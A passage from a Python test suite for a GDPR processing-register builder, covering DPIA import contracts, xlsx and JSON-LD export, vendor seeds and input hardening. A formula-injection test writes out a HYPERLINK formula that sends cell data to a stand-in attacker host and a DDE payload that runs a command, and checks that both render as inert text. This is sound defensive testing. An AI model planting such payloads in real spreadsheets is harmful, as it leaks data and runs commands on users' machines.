               "--out", str(tmp / "imp-juris.yaml"), "--json")
    try:
        report = _json.loads(proc.stdout)
    except ValueError:
        report = {}
    check("import-undeclared-regime-warns-in-json",
          proc.returncode == 0
          and any("us-co" in w for w in report.get("warnings", [])),
          proc.stdout, proc.stderr)
    return ok


DPIA_SNAPSHOT = ROOT / "tests" / "fixtures" / "dpia-manifests"


def _declared_gdpr_conclusion(m):
    """The EU/UK GDPR prior-consultation conclusion a builder-accepted manifest
    declares (the builder has already proven it equals the derived answer)."""
    juris = m.get("jurisdictions") or ["eu-gdpr"]
    rc = m.get("regulatorConclusions") or {}
    for code in ("eu-gdpr", "uk-gdpr"):
        if code in juris:
            v = (rc.get(code) or {}).get("priorConsultation")
            if v is None:
                v = m.get("art36")
            if v is not None:
                return v
    return None


def _dpia_generator_dir():
    import os
    env = os.environ.get("DPIA_GENERATOR_DIR")
    cand = Path(env) if env else ROOT.parent / "dpia-generator"
    if (cand / "scripts" / "build_dpia.js").is_file() \
            and (cand / "node_modules").is_dir():
        return cand
    return None


def run_dpia_contract(tmp):
    """Cross-repo contract: every manifest the dpia-generator builder accepts
    must import, and the importer must resolve conclusions the way the builder
    does (residual fallback, alias scoping, null = undeclared, Kenya, Québec)."""
    import json as _json
    import os
    import shutil
    ok = True

    def check(name, passed, *streams):
        nonlocal ok
        print(f"{'PASS' if passed else 'FAIL'}  {name}")
        if not passed:
            for s in streams:
                sys.stderr.write(str(s))
            ok = False

    def imp(manifest_path, register_path, activity, out):
        return subprocess.run(
            [sys.executable, IMPORT, str(manifest_path), str(register_path),
             "--activity", activity, "--role", "controller", "--out", str(out),
             "--json"], capture_output=True, text=True)

    def ref_of(proc):
        try:
            return _json.loads(proc.stdout).get("derived_dpia_ref") or {}
        except ValueError:
            return {}

    def import_all(paths, label):
        bad = []
        for mp in paths:
            proc = imp(mp, EXAMPLE, "contract-probe", tmp / f"dc-{label}.yaml")
            want = _declared_gdpr_conclusion(_json.loads(mp.read_text()))
            got = ref_of(proc).get("art36")
            if proc.returncode != 0 or "Traceback" in proc.stderr \
                    or (want is not None and got != want):
                bad.append(f"{mp.name}: exit {proc.returncode}, art36 "
                           f"{got!r} want {want!r}\n{proc.stderr}")
        return bad

    # Snapshot: always runs, no dependency on the other repo.
    snaps = sorted(DPIA_SNAPSHOT.glob("*.json"))
    bad = import_all(snaps, "snap")
    check(f"dpia-contract-snapshot-imports ({len(snaps)} manifests)",
          snaps and not bad, "\n".join(bad))

    def write(name, m):
        path = tmp / f"dc-{name}.json"
        path.write_text(_json.dumps(m))
        return path

    # Rows stating only likelihood/severity: the builder reuses them as the
    # residual scores, so the importer must too.
    m = _manifest()
    for r in m["blocks"][0]["rows"]:
        r.pop("residualLikelihood")
        r.pop("residualSeverity")
        r.pop("id")
    m["art36"] = True  # R1 inherent Medium x High -> High
    proc = imp(write("fallback", m), EXAMPLE, "x", tmp / "dc-o.yaml")
    ref = ref_of(proc)
    check("import-residual-defaults-to-inherent-scores",
          proc.returncode == 0 and ref.get("art36") is True
          and "1 High (R1)" in ref.get("residual_summary", ""),
          proc.stdout, proc.stderr)

    # The legacy art36 alias fills declared derivable regimes only; a
    # Colorado-only DPIA's alias is ignored by the builder and must neither
    # trip the cross-check nor land on the register as an Art. 36 answer.
    m = _manifest(jurisdictions=["us-co"], art36=True,
                  regulatorConclusions={"us-co": {"assessmentRequired": True}})
    proc = imp(write("co", m), EXAMPLE, "x", tmp / "dc-o.yaml")
    ref = ref_of(proc)
    check("import-art36-alias-scoped-to-declared-regimes",
          proc.returncode == 0 and "art36" not in ref
          and "residual_summary" in ref,
          proc.stdout, proc.stderr)

    # "art36": null is undeclared (the builder skips it), not a declaration
    # of None contradicting the register.
    m = _manifest(jurisdictions=["eu-gdpr"], art36=None,
                  regulatorConclusions={"eu-gdpr": {"priorConsultation": True}})
    proc = imp(write("null", m), EXAMPLE, "x", tmp / "dc-o.yaml")
    check("import-null-conclusion-is-undeclared",
          proc.returncode == 0 and ref_of(proc).get("art36") is True,
          proc.stdout, proc.stderr)

    # Kenya is derivable in the builder, so its declaration is cross-checked.
    m = _manifest(jurisdictions=["eu-gdpr", "ke-dpa"], art36=None,
                  regulatorConclusions={"eu-gdpr": {"priorConsultation": True},
                                        "ke-dpa": {"priorConsultation": False}})
    proc = imp(write("ke", m), EXAMPLE, "x", tmp / "dc-ke.yaml")
    check("import-kenya-conclusion-cross-checked",
          proc.returncode == 3 and "ke-dpa" in proc.stderr
          and not (tmp / "dc-ke.yaml").exists(),
          proc.stdout, proc.stderr)

    # Québec: the builder's ca-qc is the register's ca-qc-law25 — no false
    # coverage-gap warning when the register declares it.
    reg = base()
    reg["jurisdictions"] = ["eu-gdpr", "ca-qc-law25"]
    rpath = tmp / "dc-qc-reg.yaml"
    rpath.write_text(yaml.safe_dump(reg, sort_keys=False))
    m = _manifest(jurisdictions=["eu-gdpr", "ca-qc"],
                  regulatorConclusions={"ca-qc": {"piaRequired": True}})
    proc = imp(write("qc", m), rpath, "x", tmp / "dc-o.yaml")
    try:
        warns = _json.loads(proc.stdout).get("warnings", [])
    except ValueError:
        warns = ["unparseable"]
    check("import-quebec-code-maps-to-register",
          proc.returncode == 0 and not any("ca-qc" in w for w in warns),
          proc.stdout, proc.stderr)

    # Builder v4.5-v5.0 rules, pinned here so they hold without the live
    # check. Null residual scores mean "same as inherent", like absent ones.
    m = _manifest()
    for r in m["blocks"][0]["rows"]:
        r["residualLikelihood"] = None
        r["residualSeverity"] = None
    proc = imp(write("nullres", m), EXAMPLE, "x", tmp / "dc-o.yaml")
    ref = ref_of(proc)
    check("import-null-residual-defaults-to-inherent",
          proc.returncode == 0 and ref.get("art36") is True
          and "1 High (R1)" in ref.get("residual_summary", ""),
          proc.stdout, proc.stderr)

    # Filename prefix: only the title proper gives initials (no parenthetical,
    # no subtitle after a dash or colon); a system name with no Latin letters
    # or digits becomes "Document"; a long one is capped at 80 characters.
    def named(**over):
        m = _manifest(**over)
        return ref_of(imp(write("fname", m), EXAMPLE, "x",
                          tmp / "dc-o.yaml")).get("file")

    title = "DATA PROTECTION IMPACT ASSESSMENT (DPIA) \u2014 Quebec Law 25"
    got = [named(docTitle=title, systemName="\u8a55\u4fa1\u30b7\u30b9\u30c6\u30e0"),
           named(docTitle="Privacy Assessment: Draft Two", systemName="HR Suite"),
           named(systemName="A" * 90 + " tail")]
    check("import-filename-title-proper-and-name-fallback",
          got == ["DPIA_Document_2026-07-25.docx",
                  "PA_HR_Suite_2026-07-25.docx",
                  f"DPIA_{'A' * 80}_2026-07-25.docx"], got)

    # A screening-tier memo carries its own default title, so it ships as
    # DSA_; an explicit docTitle still wins, and the other tiers keep DPIA_.
    low = [{"type": "riskRegister", "rows": [
        {"id": "R1", "risk": "x", "likelihood": "Low", "severity": "Low"}]}]
    got = [named(tier="screening", art36=False, blocks=low),
           named(tier="screening", art36=False, blocks=low,
                 docTitle="Data Protection Assessment"),
           named(tier="standard"), named(tier="full"), named(tier=None)]
    check("import-tier-sets-default-filename-prefix",
          got == ["DSA_BioTime_Pro_T_A_2026-07-25.docx",
                  "DPA_BioTime_Pro_T_A_2026-07-25.docx"]
          + ["DPIA_BioTime_Pro_T_A_2026-07-25.docx"] * 3, got)

    # The builder refuses an unknown tier; so does the importer, cleanly.
    bad_tiers = []
    for t in ("jumbo", ["screening"], 3):
        proc = imp(write("badtier", _manifest(tier=t)), EXAMPLE, "x",
                   tmp / "dc-tier.yaml")
        if proc.returncode != 1 or '"tier" must be' not in proc.stderr \
                or "Traceback" in proc.stderr or (tmp / "dc-tier.yaml").exists():
            bad_tiers.append(f"{t!r}: exit {proc.returncode}\n{proc.stderr}")
    check("import-unknown-tier-rejected", not bad_tiers, "\n".join(bad_tiers))

    # Live parity: run the other repo's current fixtures through its builder;
    # every one it accepts must import, under the same output filename.
    gen = _dpia_generator_dir()
    if gen is None or not shutil.which("node"):
        print("SKIP  dpia-contract-live-parity (no dpia-generator checkout "
              "with node_modules; set DPIA_GENERATOR_DIR)")
        return ok
    out_root = tmp / "dpia-out"
    out_root.mkdir(exist_ok=True)
    env = dict(os.environ, DPIA_OUTPUT_ROOTS=str(out_root))
    accepted, bad = 0, []
    for fx in sorted((gen / "tests" / "fixtures").glob("*.json")):
        m = _json.loads(fx.read_text())
        if not isinstance(m, dict):
            continue
        m["outputDir"] = str(out_root / fx.stem)
        mp = write(f"live-{fx.stem}", m)
        b = subprocess.run(["node", str(gen / "scripts" / "build_dpia.js"),
                            str(mp)], capture_output=True, text=True, env=env)
        if b.returncode != 0:
            continue
        accepted += 1
        built = Path(b.stdout.strip().splitlines()[-1]).name
        more = import_all([mp], "live")
        proc = imp(mp, EXAMPLE, "contract-probe", tmp / "dc-live.yaml")
        if more:
            bad.extend(more)
        elif ref_of(proc).get("file") != built:
            bad.append(f"{fx.name}: file {ref_of(proc).get('file')!r} "
                       f"!= built {built!r}")
    check(f"dpia-contract-live-parity ({accepted} builder-accepted fixtures)",
          accepted and not bad, "\n".join(bad))
    return ok


def run_v10(tmp):
    """v0.10 features: xlsx render, activity filter + index table, vendor
    registry rendering, mirror transfer warning, xlsx import, register diff."""
    import json as _json
    ok = True
    IMPORT_XLSX = ROOT / "scripts" / "import_xlsx.py"
    DIFF = ROOT / "scripts" / "diff_register.py"

    def check(name, passed, *streams):
        nonlocal ok
        print(f"{'PASS' if passed else 'FAIL'}  {name}")
        if not passed:
            for s in streams:
                sys.stderr.write(str(s))
            ok = False

    # Multi-activity register: a second controller activity for the index
    # table, a vendors registry with one unknown flag for gap humanization.
    reg = base()
    second = copy.deepcopy(reg["activities"][0])
    second["id"], second["name"] = "crm-b2b-x", "B2B CRM"
    second["recipients"] = [{"vendor": "crm-saas"}]
    second["transfers"] = [{"destination": "United States", "mechanism": "sccs",
                            "recipient": "crm-saas"}]
    reg["activities"].append(second)
    reg["vendors"] = {"crm-saas": {"name": "CRM SaaS provider",
                                   "third_country": "unknown"}}
    path = tmp / "v10.yaml"
    path.write_text(yaml.safe_dump(reg, sort_keys=False, allow_unicode=True))

    # xlsx render: workbook opens, all sheets present, disclaimer pinned,
    # activity rows and humanized mechanism labels carried over.
    proc = subprocess.run(
        [sys.executable, BUILD, str(path), "--outdir", str(tmp / "outx"),
         "--format", "both"], capture_output=True, text=True,
    )
    xlsx = list((tmp / "outx").glob("*.xlsx"))
    sheet_ok = False
    if proc.returncode == 0 and len(xlsx) == 1:
        from openpyxl import load_workbook
        wb = load_workbook(xlsx[0])
        blob = "\n".join(str(v) for ws in wb.worksheets
                         for row in ws.iter_rows(values_only=True)
                         for v in row if v is not None)
        sheet_ok = (
            wb.sheetnames == ["Record", "Controller", "Processor", "Open questions"]
            and blob.count("AI-generated draft (ropa-builder)") >= 4
            and "crm-b2b-x" in blob
            and "Standard Contractual Clauses (Art. 46(2)(c))" in blob
            and "CRM SaaS provider" in blob
            and "vendor CRM SaaS provider — third-country status" in blob
            and "mechanism: sccs" not in blob
        )
    check("xlsx-render-workbook-sheets-disclaimer",
          proc.returncode == 0 and "xlsx validation passed" in proc.stdout and sheet_ok,
          proc.stdout, proc.stderr)

    # Formula injection (CWE-1236): a semi-trusted register value beginning
    # with a spreadsheet formula/DDE trigger must render as literal text, never
    # a live formula, in the xlsx workbook — the docx path escapes into text
    # runs; openpyxl instead infers a formula from a leading "=".
    from openpyxl import load_workbook as _lwb
    reg_inj = base()
    reg_inj["activities"][0]["name"] = '=HYPERLINK("https://evil.example/x?d="&A1,"CRM")'
    reg_inj["activities"][0]["purposes"] = ["=cmd|'/c calc'!A0", "normal purpose"]
    reg_inj["activities"][0]["toms"] = "+441234567890 support line"
    p_inj = tmp / "v10-inj.yaml"
    p_inj.write_text(yaml.safe_dump(reg_inj, sort_keys=False, allow_unicode=True))
    proc = subprocess.run(
        [sys.executable, BUILD, str(p_inj), "--outdir", str(tmp / "outinj"),
         "--format", "xlsx"], capture_output=True, text=True,
    )
    no_formula = False
    if proc.returncode == 0:
        wbi = _lwb(list((tmp / "outinj").glob("*.xlsx"))[0])
        cells = [c for wsx in wbi.worksheets for row in wsx.iter_rows() for c in row]
        # No cell is stored as a formula, and the payloads survive as text
        # byte-for-byte — v0.12.3: the earlier apostrophe prefix was stored in
        # the string, so a phone number rendered as "'+44…" in the record.
        values = [c.value for c in cells if isinstance(c.value, str)]
        no_formula = (
            all(c.data_type != "f" for c in cells)
            and any(v.startswith('=HYPERLINK("https://evil.example') for v in values)
            and any(v.startswith("=cmd|") for v in values)
            and "+441234567890 support line" in values
            and not any(v.startswith("'") for v in values)
        )
    check("xlsx-formula-injection-neutralized",
          proc.returncode == 0 and no_formula, proc.stdout, proc.stderr)

    # docx: the multi-activity controller record carries the navigation index,
    # vendor references render resolved, and the vendor gap humanizes in the
    # controller record only (the processor activity never references it).
    rec = sorted((tmp / "outx").glob("*Controller*.docx"))
    text = _docx_text(rec[0]) if rec else ""
    prec = sorted((tmp / "outx").glob("*Processor*.docx"))
    ptext = _docx_text(prec[0]) if prec else ""
    check("index-table-and-vendor-resolution-in-docx",
          "Section" in text and "2.2" in text  # index table rows
          and "CRM SaaS provider" in text
          and "crm-saas" not in text            # slugs stay in the YAML
          and "vendor CRM SaaS provider — third-country status" in text
          and "vendor CRM SaaS provider" not in ptext,
          text[:1500])

    # A transfers[].recipient link written as a vendor slug renders as the
    # vendor's name in every producible artifact (the record must not expose
    # the register's own vocabulary), and exports as the label the recipient
    # carries under dpv:hasRecipient so `covers` joins it.
    EXPORT_V10 = ROOT / "scripts" / "export_ropa.py"
    proc_x = subprocess.run(
        [sys.executable, str(EXPORT_V10), str(path), "--outdir", str(tmp / "outcov")],
        capture_output=True, text=True,
    )
    covers_join = False
    if proc_x.returncode == 0:
        doc = _json.loads(list((tmp / "outcov").glob("*.jsonld"))[0].read_text())
        for act in doc.get("dpv:hasProcess", []):
            if act.get("@id") != "#crm-b2b-x":
                continue
            labels = {r.get("rdfs:label") for r in act.get("dpv:hasRecipient", [])}
            covers = [c for t in act.get("transfers") or [] for c in t.get("covers", [])]
            covers_join = bool(covers) and all(c in labels for c in covers)
    check("covers-link-resolves-vendor-slug",
          "covers: CRM SaaS provider" in text
          and "covers: crm-saas" not in text
          and "covers: CRM SaaS provider" in blob
          and "covers: crm-saas" not in blob
          and covers_join,
          text[:1500], proc_x.stdout, proc_x.stderr)

    # --activity renders the named subset; an unknown id is a clean error.
    proc = subprocess.run(
        [sys.executable, BUILD, str(path), "--outdir", str(tmp / "outf"),
         "--activity", "crm-b2b-x"], capture_output=True, text=True,
    )
    rec = list((tmp / "outf").glob("*Controller*.docx"))
    ftext = _docx_text(rec[0]) if rec else ""
    proc2 = subprocess.run(
        [sys.executable, BUILD, str(path), "--outdir", str(tmp / "outf2"),
         "--activity", "nope"], capture_output=True, text=True,
    )
    check("activity-filter-subset-and-unknown-id",
          proc.returncode == 0 and "partial record" in proc.stdout
          and "crm-b2b-x" in ftext and "hr-recruitment" not in ftext
          and not list((tmp / "outf").glob("*Processor*.docx"))
          and proc2.returncode == 1 and "not in register" in proc2.stderr
          and "Traceback" not in proc2.stderr,
          proc.stdout, proc.stderr, proc2.stderr)

    # Mirror transfer warning: a transfers list with no third-country
    # recipient warns counsel-side (never an error, never rendered).
    reg2 = base()
    reg2["activities"][0]["recipients"] = [{"name": "Internal HR"}]
    reg2["activities"][0]["transfers"] = [{"destination": "India", "mechanism": "sccs"}]
    p2 = tmp / "v10-mirror.yaml"
    p2.write_text(yaml.safe_dump(reg2, sort_keys=False))
    proc = subprocess.run(
        [sys.executable, VALIDATE, str(p2), "--json"], capture_output=True, text=True
    )
    try:
        report = _json.loads(proc.stdout)
    except ValueError:
        report = {"warnings": []}
    check("mirror-transfer-warning-counsel-side",
          proc.returncode == 0
          and any("no recipient is flagged third_country" in w
                  for w in report.get("warnings", [])),
          proc.stdout, proc.stderr)

    # xlsx import: template roundtrip — the written template imports into a
    # valid register with imported:xlsx provenance, art9 flag, mechanism list,
    # and explicit unknowns for the sheet's silences.
    tpl = tmp / "tpl.csv"
    proc = subprocess.run(
        [sys.executable, IMPORT_XLSX, "--template", str(tpl)],
        capture_output=True, text=True,
    )
    out = tmp / "sheet-import.yaml"
    proc2 = subprocess.run(
        [sys.executable, IMPORT_XLSX, str(tpl), "--out", str(out),
         "--entity-name", "Sheet Co", "--entity-contact", "1 Way, Dublin"],
        capture_output=True, text=True,
    )
    entry = {}
    if out.exists():
        entry = (yaml.safe_load(out.read_text())["activities"] or [{}])[0]
    val = subprocess.run([sys.executable, VALIDATE, str(out)],
                         capture_output=True, text=True)
    cats = entry.get("data_categories") or []
    check("xlsx-template-import-roundtrip",
          proc.returncode == 0 and proc2.returncode == 0
          and val.returncode == 0
          and entry.get("provenance") == "imported:xlsx"
          and any(isinstance(c, dict) and c.get("special_category") == "art9"
                  for c in cats)
          and entry.get("transfers", [{}])[0].get("mechanism") == ["sccs", "uk-addendum"]
          and any(r.get("third_country") is True
                  for r in entry.get("recipients", []))
          and "Traceback" not in proc2.stderr,
          proc2.stdout, proc2.stderr, val.stderr)

    # A non-UTF-8 sheet is a clean input error, never a traceback (the
    # clean-error invariant covers every semi-trusted input path).
    latin = tmp / "latin.csv"
    latin.write_bytes("id,name,role\npayroll,Büro GmbH,controller\n".encode("latin-1"))
    proc = subprocess.run(
        [sys.executable, IMPORT_XLSX, str(latin), "--out", str(tmp / "latin.yaml")],
        capture_output=True, text=True,
    )
    check("xlsx-import-non-utf8-rejected-cleanly",
          proc.returncode == 1 and "not UTF-8" in proc.stderr
          and "Traceback" not in proc.stderr
          and not (tmp / "latin.yaml").exists(),
          proc.stdout, proc.stderr)

    # A mechanism outside the vocabulary is a clean import error, never a guess.
    bad = tmp / "bad.csv"
    bad.write_text("id,name,role,transfers\nx,X,controller,United States: handshake\n")
    proc = subprocess.run(
        [sys.executable, IMPORT_XLSX, str(bad), "--out", str(tmp / "bad.yaml")],
        capture_output=True, text=True,
    )
    check("xlsx-import-bad-mechanism-rejected",
          proc.returncode == 1 and "never guess" in proc.stderr
          and not (tmp / "bad.yaml").exists()
          and "Traceback" not in proc.stderr,
          proc.stdout, proc.stderr)

    # Merge gate: a sheet value disagreeing with the register stops the run
    # (exit 3, nothing written) until --prefer names the governing source;
    # in-place writes are refused.
    conflict = tmp / "conflict.csv"
    conflict.write_text("id,name,role\nhr-recruitment,Different Name,controller\n")
    out3 = tmp / "merge.yaml"
    proc = subprocess.run(
        [sys.executable, IMPORT_XLSX, str(conflict), "--into", str(EXAMPLE),
         "--out", str(out3)], capture_output=True, text=True,
    )
    proc2 = subprocess.run(
        [sys.executable, IMPORT_XLSX, str(conflict), "--into", str(EXAMPLE),
         "--out", str(out3), "--prefer", "sheet"], capture_output=True, text=True,
    )
    merged = {}
    if out3.exists():
        merged = next((a for a in yaml.safe_load(out3.read_text())["activities"]
                       if a.get("id") == "hr-recruitment"), {})
    proc3 = subprocess.run(
        [sys.executable, IMPORT_XLSX, str(conflict), "--into", str(EXAMPLE),
         "--out", str(EXAMPLE)], capture_output=True, text=True,
    )
    check("xlsx-import-conflict-gate-prefer-inplace",
          proc.returncode == 3 and "CONFLICT" in proc.stderr
          and proc2.returncode == 0 and merged.get("name") == "Different Name"
          and (merged.get("field_provenance") or {}).get("name") == "imported:xlsx"
          and proc3.returncode == 1 and "in place" in proc3.stderr,
          proc.stderr, proc2.stderr, proc3.stderr)

    # diff_register: identical registers report none; a changed field, an
    # added activity and --exit-code report as differences with exit 4.
    proc = subprocess.run(
        [sys.executable, DIFF, str(EXAMPLE), str(EXAMPLE)],
        capture_output=True, text=True,
    )
    proc2 = subprocess.run(
        [sys.executable, DIFF, str(EXAMPLE), str(path), "--exit-code"],
        capture_output=True, text=True,
    )
    check("diff-register-clean-and-changed",
          proc.returncode == 0 and "no differences" in proc.stdout
          and proc2.returncode == 4
          and "activity added: crm-b2b-x" in proc2.stdout
          and "vendors: crm-saas" in proc2.stdout,
          proc.stdout, proc2.stdout, proc2.stderr)
    return ok


def run_export(tmp):
    """export_ropa.py: mechanical DPV mappings only, tags carried, no guessed
    concepts, hygiene mirrored from the renderer, clean refusals."""
    import json as _json
    ok = True
    EXPORT = ROOT / "scripts" / "export_ropa.py"

    def check(name, passed, *streams):
        nonlocal ok
        print(f"{'PASS' if passed else 'FAIL'}  {name}")
        if not passed:
            for s in streams:
                sys.stderr.write(str(s))
            ok = False

    def export(reg, outdir, *extra):
        path = tmp / "exp-in.yaml"
        path.write_text(yaml.safe_dump(reg, sort_keys=False, allow_unicode=True))
        return subprocess.run(
            [sys.executable, EXPORT, str(path), "--outdir", str(tmp / outdir),
             *extra], capture_output=True, text=True,
        )

    def load_doc(outdir):
        files = list((tmp / outdir).glob("*.jsonld"))
        return _json.loads(files[0].read_text()) if len(files) == 1 else None

    # Mechanical mappings: dpv:ROPA type, entity roles, dpf → A45-3, sccs →
    # A46-2-c, disclaimer pinned, written file re-loads.
    proc = export(base(), "oute")
    doc = load_doc("oute")
    procs = (doc or {}).get("dpv:hasProcess", [])
    ctrl = next((p for p in procs if p.get("role") == "controller"), {})
    prc = next((p for p in procs if p.get("role") == "processor"), {})
    check("export-jsonld-mechanical-mappings",
          proc.returncode == 0 and doc is not None
          and doc.get("@type") == "dpv:ROPA"
          and sorted(doc["entity"]["@type"]) == ["dpv:DataController", "dpv:DataProcessor"]
          and {"@id": "eu-gdpr:A45-3"} in ctrl["transfers"][0]["dpv:hasLegalBasis"]
          and {"@id": "eu-gdpr:A46-2-c"} in prc["transfers"][0]["dpv:hasLegalBasis"]
          and "not legal advice" in doc.get("disclaimer", "")
          and "re-load check passed" in proc.stdout,
          proc.stdout, proc.stderr)

    # Never guess: an untagged register exports free text as literals with NO
    # concept references beyond the mechanical transfer mapping; a tagged one
    # carries its tags NEXT TO the literals; unknowns export verbatim and land
    # in openQuestions; the "other"-category tag warns counsel-side only.
    blob = _json.dumps((ctrl or {}).get("dpv:hasPurpose", []) +
                       ctrl.get("dpv:hasDataSubject", []) +
                       ctrl.get("dpv:hasPersonalData", []))
    no_guess = "@id" not in blob and "Assessing candidate suitability" in blob
    reg = base()
    reg["activities"][0]["concepts"] = {"purposes": ["dpv:PersonnelHiring"],
                                        "toms": ["dpv:StorageDeletion"]}
    reg["activities"][0]["toms"] = "unknown"
    proc = export(reg, "oute2")
    doc2 = load_doc("oute2")
    ctrl2 = next((p for p in (doc2 or {}).get("dpv:hasProcess", [])
                  if p.get("role") == "controller"), {})
    purp = ctrl2.get("dpv:hasPurpose", [])
    toms = ctrl2.get("dpv:hasTechnicalOrganisationalMeasure", [])
    check("export-never-guesses-and-carries-tags",
          no_guess and proc.returncode == 0
          and {"@id": "dpv:PersonnelHiring"} in purp
          and "Assessing candidate suitability for open roles" in purp
          and "unknown" in toms and {"@id": "dpv:StorageDeletion"} in toms
          and any(g.endswith(".toms") for g in doc2.get("openQuestions", []))
          and "WARNING (counsel-side)" in proc.stderr,
          proc.stdout, proc.stderr, blob[:400])

    # Hygiene mirrors the renderer: dpia_ref exports existence-only, retired
    # activities are excluded by default, art9/art10 flags carried.
    reg = base()
    reg["activities"][0]["dpia_ref"] = {
        "file": "DPIA_X.docx", "date": "2026-07-01", "screen": "mandatory",
        "residual_summary": "one High residual", "art36": True,
    }
    reg["activities"][1]["status"] = "retired"
    proc = export(reg, "oute3")
    doc3 = load_doc("oute3")
    raw3 = _json.dumps(doc3)
    a0 = (doc3 or {}).get("dpv:hasProcess", [{}])[0]
    check("export-dpia-trim-and-retired-excluded",
          proc.returncode == 0 and len(doc3.get("dpv:hasProcess", [])) == 1
          and a0.get("dpiaRef") == {"file": "DPIA_X.docx", "date": "2026-07-01"}
          and "residual" not in raw3 and "mandatory" not in raw3
          and "excluded from export" in proc.stdout
          and any(n.get("specialCategory") == "art10"
                  for n in a0.get("dpv:hasPersonalData", [])
                  if isinstance(n, dict)),
          proc.stdout, proc.stderr)

    # Refusals: invalid register exit 1, --strict with gaps exit 1, unknown
    # --activity id exit 1 — each clean, nothing written.
    bad = base()
    del bad["activities"][0]["retention"]
    p1 = export(bad, "oute4")
    gap = base()
    gap["activities"][0]["toms"] = "unknown"
    p2 = export(gap, "oute5", "--strict")
    p3 = export(base(), "oute6", "--activity", "nope")
    check("export-refusals-clean",
          p1.returncode == 1 and p2.returncode == 1 and p3.returncode == 1
          and not list((tmp / "oute4").glob("*.jsonld"))
          and not list((tmp / "oute5").glob("*.jsonld"))
          and not list((tmp / "oute6").glob("*.jsonld"))
          and all("Traceback" not in p.stderr for p in (p1, p2, p3)),
          p1.stderr, p2.stderr, p3.stderr)
    return ok


def run_vendor_library(tmp):
    """Vendor library: honesty invariants lint (dynamic over the library) and
    instantiation into a valid register."""
    ok = True
    lib = yaml.safe_load(
        (ROOT / "references" / "vendor-library" / "vendors.yaml").read_text())
    vendors = lib.get("vendors", [])
    ALLOWED_ENTRY_KEYS = {"name", "third_country", "contact", "docs"}

    problems, seen = [], set()
    for v in vendors:
        slug = v.get("vendor_slug", "?")
        entry = v.get("entry", {})
        if slug in seen:
            problems.append(f"{slug}: duplicate slug")
        seen.add(slug)
        if not (isinstance(slug, str)
                and __import__("re").match(r"^[a-z0-9][a-z0-9-]*$", slug)):
            problems.append(f"{slug}: bad slug")
        if not (isinstance(v.get("role_hint"), str) and v["role_hint"].strip()):
            problems.append(f"{slug}: role_hint missing")
        if not (v.get("ota_service") is None or isinstance(v.get("ota_service"), str)):
            problems.append(f"{slug}: ota_service must be a string or null")
        if set(entry) - ALLOWED_ENTRY_KEYS:
            problems.append(f"{slug}: entry keys outside the registry schema")
        if not (isinstance(entry.get("name"), str) and entry["name"].strip()):
            problems.append(f"{slug}: entry.name missing")
        # The load-bearing honesty rules: third_country is NEVER resolved in a
        # seed, and docs is a to-confirm scaffold, never an asserted fact.
        if entry.get("third_country") != "unknown":
            problems.append(f"{slug}: third_country must ship as 'unknown'")
        if "confirm" not in str(entry.get("docs", "")).lower():
            problems.append(f"{slug}: docs must carry to-confirm language")
    lint = not problems and len(vendors) >= 5
    print(f"{'PASS' if lint else 'FAIL'}  vendor-library-honesty-invariants "
          f"({len(vendors)} vendor seeds)")
    if not lint:
        sys.stderr.write("\n".join(problems) + "\n")
        ok = False

    # Instantiation: all seeds into a vendors: registry, one activity
    # referencing each — validates at exit 0 (unknown flags are gaps, and no
    # transfer entries are required because nothing is flagged true).
    reg = base()
    reg["vendors"] = {v["vendor_slug"]: dict(v["entry"]) for v in vendors}
    reg["activities"][0]["recipients"] = [
        {"vendor": s} for s in sorted(reg["vendors"])]
    reg["activities"][0]["transfers"] = "none"
    path = tmp / "vendor-instantiation.yaml"
    path.write_text(yaml.safe_dump(reg, sort_keys=False, allow_unicode=True))
    proc = subprocess.run(
        [sys.executable, VALIDATE, str(path)], capture_output=True, text=True)
    inst = proc.returncode == 0 and "Traceback" not in proc.stderr
    print(f"{'PASS' if inst else 'FAIL'}  vendor-library-instantiates-valid "
          f"(exit {proc.returncode}, want 0)")
    if not inst:
        sys.stderr.write(proc.stderr)
        ok = False
    return ok


def run_overlay(tmp):
    """Overlay regimes: module-routing warning is counsel-side; the record
    carries humanized regime labels, never raw codes or module text."""
    import json as _json
    sys.path.insert(0, str(ROOT / "scripts"))
    from validate_register import REGIMES  # noqa: E402
    overlay_codes = sorted(c for c, r in REGIMES.items() if r["overlay"])

    ok = True
    reg = base()
    reg["jurisdictions"] = ["eu-gdpr"] + overlay_codes
    path = tmp / "overlay.yaml"
    path.write_text(yaml.safe_dump(reg, sort_keys=False))

    proc = subprocess.run(
        [sys.executable, VALIDATE, str(path), "--json"], capture_output=True, text=True
    )
    try:
        report = _json.loads(proc.stdout)
    except ValueError:
        report = {"warnings": []}
    modules = ROOT / "references" / "jurisdictions"
    # Every overlay code in the registry must route to a module file that
    # actually ships — a registry entry without its module is a broken promise.
    routed = proc.returncode == 0 and all(
        any(f"references/jurisdictions/{code}.md" in w for w in report["warnings"])
        and (modules / f"{code}.md").is_file()
        for code in overlay_codes
    )
    print(f"{'PASS' if routed else 'FAIL'}  overlay-warning-routes-to-existing-module "
          f"({len(overlay_codes)} overlay regimes, exit {proc.returncode})")
    if not routed:
        sys.stderr.write(proc.stdout + proc.stderr)
        ok = False

    proc = subprocess.run(
        [sys.executable, BUILD, str(path), "--outdir", str(tmp / "outov")],
        capture_output=True, text=True,
    )
    rec = list((tmp / "outov").glob("*Controller*"))
    text = _docx_text(rec[0]) if rec else ""
    rendered = (
        proc.returncode == 0
        and all(REGIMES[code]["label"] in text for code in overlay_codes)
        and all(code not in text for code in overlay_codes)  # raw codes stay in the YAML
        and "references/jurisdictions" not in text           # module routing never renders
    )
    print(f"{'PASS' if rendered else 'FAIL'}  overlay-regimes-render-humanized (exit {proc.returncode})")
    if not rendered:
        sys.stderr.write(proc.stdout + proc.stderr + "\n" + text[:600])
        ok = False
    return ok


def run_hardening(tmp):
    """v0.12.2: input-hardening checks that need raw files rather than a
    mutated register — duplicate YAML keys, an xlsx zip bomb, importers
    overwriting their own input, an entity name longer than a filename."""
    import io
    import json as _json
    import zipfile
    ok = True

    def check(name, passed, *streams):
        nonlocal ok
        print(f"{'PASS' if passed else 'FAIL'}  {name}")
        if not passed:
            for s in streams:
                sys.stderr.write(s)
            ok = False

    # A repeated key used to resolve last-wins: a second `recipients:` line
    # dropped the third-country recipient and with it the transfer gate.
    text = EXAMPLE.read_text()
    first = text.index("    recipients:")
    dup = text[:first] + "    recipients: [Internal HR]\n" + text[first:]
    path = tmp / "dupkey.yaml"
    path.write_text(dup)
    proc = subprocess.run([sys.executable, VALIDATE, str(path)],
                          capture_output=True, text=True)
    check("duplicate-yaml-key-rejected",
          proc.returncode == 1 and "duplicate key 'recipients'" in proc.stderr
